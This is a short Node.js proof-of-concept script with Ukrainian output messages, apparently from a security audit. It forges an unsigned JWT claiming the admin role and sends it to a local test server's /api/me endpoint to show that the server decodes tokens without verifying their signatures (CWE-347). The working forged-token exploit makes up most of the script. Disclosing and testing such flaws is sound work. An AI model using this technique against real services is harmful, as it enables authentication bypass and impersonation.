'use strict';

const { startServer, call, logReq, logRes, hr } = require('./_helper');

function b64url(obj) {
  return Buffer.from(JSON.stringify(obj)).toString('base64url');
}

(async () => {
  const { server, base } = await startServer();
  hr('PoC V5 - відсутня перевірка підпису JWT (jwt.decode), CWE-347');

  const header = b64url({ alg: 'HS256', typ: 'JWT' });
  const payload = b64url({ sub: 'admin', role: 'admin' });
  const forged = `${header}.${payload}.not-a-real-signature`;
  console.log('Викуваний токен (підпис недійсний):');
  console.log(`  ${forged}`);
  console.log('');

  logReq('GET', '/api/me', { token: forged });
  const res = await call(base, 'GET', '/api/me', { token: forged });
  logRes(res);

  console.log(`РЕЗУЛЬТАТ: сервер ${res.status === 200 ? 'ПРИЙНЯВ підроблений токен' : 'відхилив токен'}`
    + `${res.status === 200 ? ` і видав профіль "${res.data.username}" (role=${res.data.role}).` : '.'}`);
  console.log('Підпис не перевіряється → повний обхід автентифікації/видавання себе за іншого.');

  server.close();
})();
